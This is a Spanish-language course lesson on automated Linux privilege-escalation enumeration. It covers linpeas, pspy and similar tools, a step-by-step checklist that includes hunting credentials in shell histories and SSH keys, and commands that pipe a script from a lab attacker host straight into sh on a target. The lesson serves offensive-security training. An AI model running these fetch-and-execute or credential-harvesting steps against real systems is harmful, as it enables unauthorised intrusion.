# 🤖 Automatización y metodología

<img src="../0-assets/04-linpeas.svg" alt="Enumeración automatizada" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Usar herramientas de enumeración automatizada
- Interpretar su salida con criterio
- Seguir una metodología que no deje huecos
- Transferir herramientas al objetivo

---

## 📚 Las herramientas de enumeración

Enumerar a mano es lento. Las herramientas automatizan la recolección:

| Herramienta | Qué hace |
| --- | --- |
| **linpeas** | Enumeración exhaustiva; resalta vectores por color |
| **LinEnum** | Alternativa clásica |
| **pspy** | Monitoriza procesos y cron **sin privilegios** |
| **linux-smart-enumeration (lse)** | Enumeración por niveles de detalle |
| **linux-exploit-suggester** | Sugiere exploits de kernel según la versión |

```bash
# Transferir linpeas al objetivo y ejecutar
# (desde tu Kali, sirviendo el archivo)
python3 -m http.server 8000
# en el objetivo:
curl http://192.168.56.1:8000/linpeas.sh | sh
```

---

## 🎨 Interpretar linpeas

linpeas usa colores para la **probabilidad**:

- **Rojo/amarillo (fondo)**: casi seguro un vector (`99% PE vector`).
- **Rojo**: interesante.
- **Amarillo**: digno de revisar.

Pero no te fíes ciegamente: linpeas **señala**, tú **confirmas** y entiendes. Un informe que dice «linpeas lo marcó» no explica nada.

---

## 🧭 La metodología (que no deja huecos)

Sigue siempre el mismo orden para no olvidar nada:

```
1. ¿Quién soy?         id, groups, sudo -l
2. Sistema             uname -a, os-release, ps aux
3. SUID/SGID/caps      find -perm, getcap
4. Tareas              crontab, pspy
5. Archivos            writable, configs, backups, historiales
6. Red/servicios       ss -tlnp (servicios locales)
7. Credenciales        .bash_history, configs, claves SSH
8. Kernel              version → exploit (último recurso)
```

Marca cada punto. El vector suele estar en lo que **no** revisaste.

---

## 📦 Transferir herramientas

Para llevar linpeas/pspy al objetivo sin internet:

```bash
# Servidor en tu Kali
python3 -m http.server 8000
# En el objetivo (según lo disponible)
wget http://192.168.56.1:8000/linpeas.sh
curl http://192.168.56.1:8000/linpeas.sh -o linpeas.sh
# Si no hay salida a internet, usa la shell para pegar o SCP
```

---

## 🔗 Cierre

```
16 Escalada en Linux   → de usuario a root en Linux
17 Escalada en Windows → el equivalente en Windows
18-19 Active Directory → escalar a escala de dominio
20 Post-explotación    → qué haces una vez root
```

---

## ✅ Comprueba que entendiste

1. ¿Qué aporta pspy que un `ps` puntual no?
2. ¿Por qué no basta decir «linpeas lo marcó» en el informe?
3. ¿Por qué seguir siempre el mismo orden de enumeración?

[← Kernel y servicios](03-kernel-servicios.md) · [Ejercicios →](../2-ejercicios/01-enumeracion.md)